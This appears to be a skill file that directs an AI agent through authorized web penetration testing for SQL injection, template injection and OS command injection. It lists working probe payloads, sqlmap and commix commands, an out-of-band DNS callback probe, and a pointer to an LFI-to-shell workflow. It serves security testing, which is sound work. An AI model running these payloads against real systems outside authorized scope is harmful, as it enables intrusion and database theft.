---
name: sqli-ssti-rce
description: "Invoke this skill when testing web forms, JSON/REST parameters, headers, or query strings for SQL Injection (SQLi), Server-Side Template Injection (SSTI), OS Command Injection, or Deserialization leading to DB read or RCE."
---

# SQLi, SSTI & Command Injection Verification

Systematic server-side injection methodology using installed CLI tools (`sqlmap`, `commix`, `curl`, `python3`) inside an **authorized** scope.

## 1. Candidate Discovery & Triage
- Identify dynamic parameters in query strings, JSON/form bodies, cookies, `X-Forwarded-For`, `User-Agent`, sorting (`sort`, `orderBy`, `dir`), search (`q`, `filter`), and export/template rendering inputs.
- Probe non-destructively first:
  - **SQLi**: single quote `'`, double quote `"`, boolean pair `' OR '1'='1` vs `' OR '1'='2`, or timing diff (`SLEEP(5)`, `pg_sleep(5)`).
  - **SSTI**: polyglot probes `${{<%[%'"}}%\` and arithmetic expressions `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`; confirm engine (`{{7*'7'}}` = `49` in Twig vs `7777777` in Jinja2).
  - **Command Injection**: benign time-delay or DNS callback probes (`; sleep 5 #`, `| id`, `$(nslookup <interactsh>)`).

## 2. Controlled Tooling Escalation
- **SQLi**: save the exact raw HTTP request to `req.txt` and run:
  `sqlmap -r req.txt --batch --level=3 --risk=2 --current-db --current-user --threads=2`
  *(Never use `--os-shell` or write/drop tables unless explicitly authorized; `--current-db` / `--schema` / 1 benign non-sensitive row or version string is sufficient proof.)*
- **Command Injection**: verify with `commix --url=... --batch` or bounded `curl` timing/OOB (`interactsh-client`).
- **PHP LFI -> RCE**: if file inclusion is confirmed on PHP targets, hand off to or apply the `php2shell` skill workflow.

## 3. Clean Proof of Concept
- Always document the exact parameter, payload, baseline vs injected response/timing, and minimal non-destructive output (`@@version`, `id`, or `49`).
